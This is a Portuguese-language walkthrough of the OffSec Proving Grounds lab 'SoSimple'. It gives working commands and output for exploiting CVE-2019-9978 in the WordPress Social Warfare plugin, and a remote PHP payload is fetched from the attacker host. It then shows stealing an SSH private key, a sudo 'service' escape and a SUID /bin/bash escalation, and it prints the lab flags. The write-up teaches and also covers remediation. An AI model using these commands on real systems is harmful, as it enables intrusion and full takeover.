---
tags: [pentest, ctf, writeup, "OffSec Proving Grounds", "wordpress", "CVE-2019-9978", "rce", "ssh-key-reuse", "gtfobins", "sudo", "writable-path"]
alvo: "192.168.159.78"
hostname: "so-simple"
plataforma: "OffSec Proving Grounds"
servico: "wordpress-social-warfare"
cve: "CVE-2019-9978"
nivel: "Intermediate"
status: "rooted"
data: "2026-08-20"
atacante_ip: "192.168.45.183 (tun0 - VPN do lab)"
---

# Walkthrough — SoSimple (192.168.159.78)

> **📁 Artefatos:** `payload.txt` (payload de RCE do CVE-2019-9978) e `max_id_rsa` (chave SSH privada de `max` exfiltrada via RCE) — ambos salvos nesta pasta.

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web](#fase-2--enumeração-web)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 22/ssh + 80/http (Apache, título "So Simple")
  → Enum web (feroxbuster) → /wordpress (WP 5.4.2) + /mybackup.txt
    → mybackup.txt em Base32 → senha "opensesame" (ISCA — não loga em nada)
      → Plugin Social Warfare 3.5.0 → CVE-2019-9978 (RCE não autenticado) → www-data
        → /home/max/.ssh/id_rsa legível (mundo) = par de authorized_keys → SSH como max
          → sudo -l: (steven) NOPASSWD /usr/sbin/service → GTFOBins → shell como steven
            → sudo -l: (root) NOPASSWD /opt/tools/server-health.sh (INEXISTENTE, /opt gravável por steven)
              → cria o script malicioso → chmod +s /bin/bash → root (euid=0)
```

**Resumo executivo:** A máquina é uma cadeia clássica de múltiplos pivôs. O foothold é uma RCE não autenticada num plugin desatualizado do WordPress (Social Warfare 3.5.0, CVE-2019-9978). A partir de `www-data`, uma chave SSH privada deixada com permissão de leitura para todos permite virar `max`. De `max` para `steven`, abusa-se de um `sudo` que permite rodar `service` como outro usuário (GTFOBins). O passo final é o mais elegante: `steven` pode rodar como root um script que **não existe**, dentro de um diretório (`/opt`) que ele **pode escrever** — basta criar o script.

**Detalhe crítico (P9/lição de memória):** todos os arquivos de flag "óbvios" (`user.txt`, `flag.txt`, `personal.txt`, `/root/root.txt`) são iscas com mensagens de gozação. As flags reais seguem a convenção OffSec: `local.txt` e `proof.txt`.

---

## Como pensar neste alvo

- **Observação inicial:** só 2 portas (22 e 80). O `nmap` mostra título HTTP "So Simple" e a home é uma única imagem sobre fundo vermelho com um comentário no HTML: `just look further :)`.
- **Restrição:** a home não tem CMS aparente — o WordPress está num subdiretório `/wordpress`, que só aparece via fuzzing.
- **Pergunta ofensiva 1:** "o comentário 'look further' e a imagem são pista ou distração?" → A imagem (`so-simple.png`) foi testada para esteganografia/metadados (nada útil); o verdadeiro "look further" era rodar fuzzing de diretórios.
- **Hipótese:** havendo WordPress, o vetor mais provável é um plugin desatualizado — enumerar plugins pelo código-fonte da home do WP.
- **Teste → resultado:** o HTML do WP referencia `social-warfare/...?ver=3.5.0` — versão notoriamente vulnerável (CVE-2019-9978, RCE sem auth). Confirmado.
- **Pergunta ofensiva 2:** "a senha `opensesame` do backup serve para algo?" → Testada em `wp-login` e SSH (`admin`, `sam`) → falhou em tudo. É uma **isca** proposital. Seguiu-se pela RCE do plugin, que não precisa de credencial.

---

## Conceitos para iniciante total

### WordPress plugin RCE (CVE-2019-9978 — Social Warfare)

- **O que é:** o plugin Social Warfare (< 3.5.3) expõe um parâmetro de "debug" (`swp_debug=load_options`) que baixa conteúdo de uma URL fornecida pelo atacante (`swp_url`) e o passa para a função `eval()` do PHP **sem validação**.
- **Por que o bug existe:** o código extrai o texto entre tags `<pre>...</pre>` da URL remota e monta a string `return <conteúdo>;`, executando-a com `eval()`. Qualquer PHP colocado ali roda no servidor.
- **Efeito prático:** execução de comando arbitrário como o usuário do servidor web (`www-data`), sem login.
- **Analogia:** é como um formulário que diz "cole aqui a receita e eu cozinho" — mas em vez de conferir se é comida, ele executa qualquer instrução, inclusive "abra a porta dos fundos".

### Base32

- **O que é:** codificação binário-para-texto usando 32 caracteres (A–Z e 2–7), reconhecível por só ter letras maiúsculas e dígitos 2-7, frequentemente terminando em `=`.
- **Por que aparece em CTF:** disfarça texto legível (uma senha, aqui) como uma string aparentemente aleatória.
- **Efeito prático:** `base32 -d` recupera a frase original — neste caso uma senha que acaba sendo isca.

### Reuso de chave SSH / permissão frouxa

- **O que é:** a chave privada (`id_rsa`) de um usuário foi deixada com permissão de leitura para todos (`-r--r--r--` efetivo para `www-data`), e o `authorized_keys` correspondente autoriza login.
- **Por que o bug existe:** chaves privadas nunca deveriam ser legíveis por outros usuários. Aqui, o dono é `root` mas o arquivo estava world-readable.
- **Efeito prático:** qualquer processo (inclusive nossa RCE como `www-data`) lê a chave e loga como `max`.

### sudo + GTFOBins (`service`)

- **O que é:** `max` pode executar `/usr/sbin/service` como o usuário `steven` sem senha. `service` aceita um caminho de script e o executa — GTFOBins documenta como transformar isso em shell.
- **Efeito prático:** `sudo -u steven /usr/sbin/service ../../../tmp/x.sh` roda nosso script como `steven`.
- **GTFOBins:** https://gtfobins.github.io/gtfobins/service/#sudo

### Script sudo inexistente em diretório gravável

- **O que é:** `steven` pode rodar `/opt/tools/server-health.sh` como root — mas o arquivo e até o diretório `/opt/tools` **não existem**, e `/opt` pertence a `steven`.
- **Por que o bug existe:** a regra sudo foi criada antes do script; combinada com um diretório pai gravável, permite ao usuário **criar** o binário que o sudo vai executar como root.
- **Efeito prático:** `steven` cria `/opt/tools/server-health.sh` com `chmod +s /bin/bash`, roda via sudo → `/bin/bash` vira SUID root → `bash -p` = shell root.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.159.78` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname | `so-simple` (visto pós-shell) |
| Ferramentas usadas | `nmap, curl, whatweb, feroxbuster, base32, searchsploit, python3 (http.server), ssh, sshpass` |
| Wordlists | `/usr/share/seclists/Discovery/Web-Content/raft-large-words.txt` |
| CVE | CVE-2019-9978 (Social Warfare < 3.5.3 RCE) |
| Referência externa | https://github.com/mpgn/CVE-2019-9978 (mecanismo do eval + diff do fix) |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** mapear a superfície de ataque.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.159.78
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Só portas abertas | Reduz ruído |
| `-T5` | Timing agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula ping | Host pode bloquear ICMP |
| `-n` | Sem DNS | Evita atraso |

**Saída obtida:**

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

**O que observar:** superfície mínima — só SSH e HTTP.

**Decisão tomada:** scan detalhado nas portas 22 e 80.

### Etapa 2 — Versões e scripts

**O que fazer:**

```bash
nmap -p22,80 -sC -sV -oN /tmp/nmap_192.168.159.78.txt 192.168.159.78
```

**Saída obtida:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: So Simple
|_http-server-header: Apache/2.4.41 (Ubuntu)
```

**O que observar:**
- `http-title: So Simple` → temático, não é nome de CMS.
- OpenSSH 8.2p1 / Apache 2.4.41 = Ubuntu 20.04, versões estáveis sem CVE direto.
- Sem `Location` de redirecionamento → sem domínio virtual.

**Decisão tomada:** sem CMS na home → enumeração web manual + fuzzing.

---

## Fase 2 — Enumeração Web

**Hipótese/Objetivo:** identificar tecnologia e conteúdo escondido.

**O que fazer (cabeçalhos + fingerprint + código-fonte da home):**

```bash
curl -sI http://192.168.159.78 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.159.78
curl -s http://192.168.159.78/
```

**Saída obtida (home):**

```
Server: Apache/2.4.41 (Ubuntu)
...
<title>So Simple</title>
<body style="background-color:red;">
<img src="so-simple.png" alt="so simple" width="1900" height="790">
<!--- Hi, nothing obvious here at the bottom of the source-code, just look further :) --->
```

**O que observar:** `whatweb` não identificou CMS (a home é HTML estático). O comentário `just look further` é o convite ao fuzzing.

**Decisão: rodar feroxbuster?** → Sim, página genérica sem pista de tecnologia.

```bash
feroxbuster -u http://192.168.159.78 \
  -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt \
  -x php,html,txt,bak,zip,env,json,xml,png -t 100 --depth 3 -C 404,403
```

**Saída obtida (essencial):**

```
301  http://192.168.159.78/wordpress => /wordpress/
200  http://192.168.159.78/wordpress/wp-login.php
200  http://192.168.159.78/mybackup.txt
```

### Decodificar mybackup.txt

```bash
curl -s http://192.168.159.78/mybackup.txt
```

```
JEQGQYLWMUQHI3ZANNSWK4BAORUGS4ZAOBQXG43XN5ZGIIDTN5WWK53IMVZGKIDTMFTGK3DZEBRGKY3BOVZWKICJEBRWC3RHOQQHEZLNMVWWEZLSEBUXIORAN5YGK3TTMVZWC3LF
```

String em maiúsculas + dígitos → cara de **Base32**:

```bash
echo "JEQGQYLW...C3LF" | base32 -d
```

```
I have to keep this password somewhere safely because I can't remember it: opensesame
```

**O que observar:** senha `opensesame`. Testada em `wp-login.php` (usuário `admin`, confirmado via `?author=1`) e em SSH (`admin`, `sam`) → **todas falharam**. É uma isca.

### Enumerar o WordPress e seus plugins

O `wp-login` e o REST author scan confirmam WordPress 5.4.2, usuário `admin`. O código-fonte da home do WP (`/wordpress/`) revela os plugins carregados:

```bash
curl -s http://192.168.159.78/wordpress/ | grep -oE "plugins/[a-z-]+"
```

```
plugins/social-warfare   (?ver=3.5.0)
plugins/simple-cart-solution
```

**Decisão tomada:** Social Warfare **3.5.0** é vulnerável ao CVE-2019-9978 (RCE não autenticado). Esse é o foothold — não precisa da senha isca.

> Também foi encontrado o plugin **Simple File List** (via `/wp-content/uploads/simple-file-list/`), que tem outra RCE conhecida (EDB 48449) — um segundo vetor válido de foothold, não necessário aqui.

---

## Fase 3 — Exploração / Foothold

### Entender o mecanismo (CVE-2019-9978)

O plugin baixa `swp_url`, remove `<pre>`/`</pre>` do conteúdo e executa `eval('return '.$conteúdo.';')`. Basta hospedar um arquivo com PHP dentro de `<pre>`.

**Payload (`payload.txt`):**

```php
<pre>(function(){system($_GET['cmd']);})()</pre>
```

### Hospedar o payload e disparar a RCE

```bash
# no diretório do payload:
python3 -m http.server 8000 &

curl -s "http://192.168.159.78/wordpress/wp-admin/admin-post.php?swp_debug=load_options&swp_url=http://192.168.45.183:8000/payload.txt&cmd=id"
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**O que observar:** RCE confirmada como `www-data`. O log do `http.server` mostra o alvo buscando `payload.txt?swp_debug=get_user_options` — o plugin anexa esse parâmetro sozinho, confirmando o fluxo do código vulnerável.

### Helper de execução

Para enumerar de forma limpa, uma função que dispara o comando e corta o HTML de erro do WordPress da resposta:

```bash
rce() {
  curl -s "http://192.168.159.78/wordpress/wp-admin/admin-post.php?swp_debug=load_options&swp_url=http://192.168.45.183:8000/payload.txt" \
    --data-urlencode "cmd=$1" -G 2>/dev/null | sed '/<!DOCTYPE html>/,$d'
}
```

### Exfiltrar a chave SSH de max

```bash
rce "cat /etc/passwd | grep -v nologin | grep -v false"
rce "ls -la /home/max/.ssh"
```

```
root:x:0:0:root:/root:/bin/bash
max:x:1000:1000:roel:/home/max:/bin/bash
steven:x:1001:1001:Steven,,,:/home/steven:/bin/bash
---
-rw-r--r-- 1 max  max     568  authorized_keys
-rwxr-xr-x 1 root root   2602  id_rsa        <-- legível por todos!
-rw-r--r-- 1 root root    568  id_rsa.pub
```

**O que observar:** `id_rsa` é world-readable e sua pública corresponde a `authorized_keys`. Exfiltrar e usar:

```bash
rce "cat /home/max/.ssh/id_rsa" | sed -n '/BEGIN OPENSSH/,/END OPENSSH/p' > max_id_rsa
chmod 600 max_id_rsa
ssh -i max_id_rsa max@192.168.159.78 'id'
```

```
uid=1000(max) gid=1000(max) groups=1000(max),4(adm),24(cdrom),30(dip),46(plugdev),116(lxd)
```

**Foothold estável como `max`.**

---

## Fase 4 — Pós-exploração

**Reconhecimento imediato + flag de usuário (OffSec = `local.txt`, não `user.txt`):**

```bash
ssh -i max_id_rsa max@192.168.159.78 'id; cat user.txt; cat local.txt; sudo -l'
```

**Saída obtida:**

```
This is not the flag you're looking for...      <-- user.txt é ISCA
399117ea319be3abe7608f3720a5d5fc                <-- local.txt (flag real)

User max may run the following commands on so-simple:
    (steven) NOPASSWD: /usr/sbin/service
```

**O que observar:**
- `user.txt` é isca — a flag de usuário real está em `local.txt`: `399117ea319be3abe7608f3720a5d5fc`.
- `max` está no grupo `lxd` (vetor alternativo de root via container privilegiado) **e** pode rodar `service` como `steven`. Seguimos pela cadeia narrativa (`steven`).

---

## Fase 5 — Escalação de Privilégios

### Passo 1 — max → steven (GTFOBins: service)

> **Regra de ouro:** primeiro check é sempre `sudo -l` (feito acima).

`service` executa o caminho passado como argumento. Como os args `-c` não passam limpo, o método confiável é gravar um script e apontá-lo:

**GTFOBins:** https://gtfobins.github.io/gtfobins/service/#sudo

```bash
ssh -i max_id_rsa max@192.168.159.78 '
cat > /tmp/se.sh << "SCRIPT"
#!/bin/sh
id
sudo -n -l 2>&1
SCRIPT
chmod +x /tmp/se.sh
sudo -u steven /usr/sbin/service ../../../tmp/se.sh'
```

**Saída obtida:**

```
uid=1001(steven) gid=1001(steven) groups=1001(steven)
...
User steven may run the following commands on so-simple:
    (root) NOPASSWD: /opt/tools/server-health.sh
```

**O que observar:** `steven` pode rodar `/opt/tools/server-health.sh` **como root**.

### Passo 2 — steven → root (script sudo inexistente + /opt gravável)

Verificar o script:

```bash
# via o mesmo mecanismo service->steven
ls -la /opt/tools/server-health.sh   → No such file or directory
ls -ld /opt                          → drwxr-xr-x 2 steven steven /opt
```

**O que observar:** o script **não existe**, o diretório `/opt/tools` **não existe**, e `/opt` é **de propriedade de steven**. Logo, `steven` cria o caminho e o conteúdo que o sudo vai executar como root.

**Exploração (encadeada em um único script executado como steven):**

```bash
ssh -i max_id_rsa max@192.168.159.78 '
cat > /tmp/se.sh << "SCRIPT"
#!/bin/sh
mkdir -p /opt/tools
cat > /opt/tools/server-health.sh << "EOF2"
#!/bin/bash
chmod +s /bin/bash
EOF2
chmod +x /opt/tools/server-health.sh
sudo -n /opt/tools/server-health.sh
ls -la /bin/bash
SCRIPT
chmod +x /tmp/se.sh
sudo -u steven /usr/sbin/service ../../../tmp/se.sh'
```

**Saída obtida:**

```
-rwsr-sr-x 1 root root 1183448 Feb 25  2020 /bin/bash   <-- SUID setado
```

**Obter shell root e a flag (`proof.txt`):**

```bash
ssh -i max_id_rsa max@192.168.159.78 '/bin/bash -p -c "id; cat /root/proof.txt"'
```

```
uid=1000(max) gid=1000(max) euid=0(root) egid=0(root) groups=0(root),...,116(lxd),1000(max)
c2f96e03a247d9d73194e5687ba412a7
```

**O que observar:** `/root/root.txt` e `/root/flag.txt` também são iscas ("This is not the flag..."). A flag de root real está em `/root/proof.txt`: `c2f96e03a247d9d73194e5687ba412a7`.

---

## Alternativa visual com Burp Suite

**Não executado — alternativa didática.** A RCE do CVE-2019-9978 é um único `GET` com parâmetros, perfeito para o Repeater do Burp:

**🖥️ Na interface (jeito humano):**
1. Firefox com proxy `127.0.0.1:8080`.
2. Enviar a requisição para o Repeater:
   `GET /wordpress/wp-admin/admin-post.php?swp_debug=load_options&swp_url=http://192.168.45.183:8000/payload.txt&cmd=id`
3. Alterar o parâmetro `cmd` a cada envio para iterar comandos, observando a resposta antes do bloco `<!DOCTYPE html>`.

**🤖 Como eu fiz (equivalente headless):**

```bash
curl -s ".../admin-post.php?swp_debug=load_options&swp_url=http://LHOST:8000/payload.txt&cmd=id"
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| Senha `opensesame` do Base32 não logava em WP nem SSH | Credencial era isca proposital | Ignorar e ir pela RCE do plugin (não precisa de credencial) |
| Exploit pronto do Simple File List (EDB 48449) falhou no upload (`404`) | Endpoints `ee-upload-engine.php` retornavam 404 (vetor não era esse plugin) | Trocar para o vetor Social Warfare, confirmado pelo `?ver=3.5.0` no HTML |
| Reverse shell bash (`/dev/tcp`) via RCE demorou/instável para conectar | Contexto do `eval` + quoting da URL | Execução de comandos direta via `curl`/RCE foi mais confiável que estabilizar o reverse shell |
| `sudo -u steven service ... -c "cmd"` não passava os comandos | `service` executa o caminho como script; args extras não chegam | Gravar os comandos num arquivo `/tmp/se.sh` e apontar o `service` para ele |
| `/opt/tools/server-health.sh` não existia | Regra sudo criada antes do script | `/opt` era gravável por steven → **criar** o script malicioso |
| Flags "não encontradas" nos nomes óbvios | `user.txt`/`flag.txt`/`root.txt` são iscas | Ler o **conteúdo**; flags reais em `local.txt` e `proof.txt` (convenção OffSec) |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| RCE não autenticada (CVE-2019-9978) | Plugin Social Warfare 3.5.0 passa entrada remota para `eval()` sem validação | Atualizar para ≥ 3.5.3; manter plugins do WordPress atualizados e remover os não usados |
| Chave SSH privada legível por todos | `id_rsa` deixado world-readable no `.ssh` de max | `chmod 600` na chave; nunca permitir leitura de chaves privadas por outros usuários/serviços |
| sudo permite `service` como outro usuário | Regra sudo excessivamente permissiva (binário que escapa para shell) | Remover a regra ou restringir a subcomandos seguros; evitar binários GTFOBins em sudoers |
| sudo aponta para script inexistente em diretório gravável | Regra sudo criada antes do arquivo + `/opt` de propriedade do usuário | Criar o script primeiro, torná-lo root:root 755 num diretório não-gravável; auditar sudoers apontando para caminhos ausentes |
| Senha de backup exposta na web (`mybackup.txt`) | Arquivo sensível publicado no webroot | Nunca publicar segredos no webroot; usar cofre dedicado |

---

## Glossário

- **CVE-2019-9978** — RCE não autenticada no plugin Social Warfare (< 3.5.3) do WordPress via `eval()` de conteúdo remoto.
- **Base32** — codificação binário-para-texto (A–Z, 2–7); reversível com `base32 -d`.
- **RCE (Remote Code Execution)** — execução de código arbitrário no servidor remoto.
- **GTFOBins** — catálogo de binários Unix abusáveis para escalar privilégio/escapar restrições (https://gtfobins.github.io).
- **SUID** — bit que faz um binário rodar com o UID do dono (aqui, root em `/bin/bash`).
- **EUID (Effective User ID)** — identidade efetiva usada pelo kernel para permissões; o que `bash -p` preserva.
- **Rabbit hole / isca** — pista proposital que não leva à solução (senha `opensesame`, flags falsas).
- **authorized_keys / id_rsa** — par de chaves SSH; a privada autentica contra a pública autorizada.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes do ferox
- [x] Arquivo de versão / plugins do CMS checados (Social Warfare 3.5.0 via HTML) antes de insistir em qualquer exploit
- [x] Vetor confirmado no alvo (`cmd=id` retornou www-data) antes de avançar
- [x] Credencial isca (`opensesame`) testada e descartada antes de mudar de abordagem
- [x] `sudo -l` como primeiro check pós-shell (em cada pivô: max e steven)
- [x] Reconhecimento de superfície após cada pivô de usuário
- [x] Flags localizadas por leitura de **conteúdo** — `user.txt`/`flag.txt`/`root.txt` eram iscas; reais em `local.txt`/`proof.txt`
- [x] Artefatos salvos: `payload.txt`, `max_id_rsa`
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap portas (22,80) → nmap versões (OpenSSH 8.2p1 / Apache 2.4.41, título "So Simple")
  → curl -sI + whatweb → home sem CMS, comentário "look further"
    → feroxbuster (raft-large-words) → /wordpress (WP 5.4.2) + /mybackup.txt
      → base32 -d mybackup.txt → "opensesame" (ISCA — não loga em nada)
        → HTML do WP → plugin Social Warfare 3.5.0 → CVE-2019-9978
          → payload <pre>system($_GET[cmd])</pre> hospedado + swp_url → RCE como www-data
            → exfiltra /home/max/.ssh/id_rsa (world-readable) → ssh como max
              → flag user (local.txt): 399117ea319be3abe7608f3720a5d5fc
              → sudo -l: (steven) NOPASSWD service → GTFOBins → shell steven
                → sudo -l: (root) NOPASSWD /opt/tools/server-health.sh (inexistente, /opt gravável)
                  → cria script com chmod +s /bin/bash → sudo → bash -p → root (euid=0)
                    → flag root (proof.txt): c2f96e03a247d9d73194e5687ba412a7
```
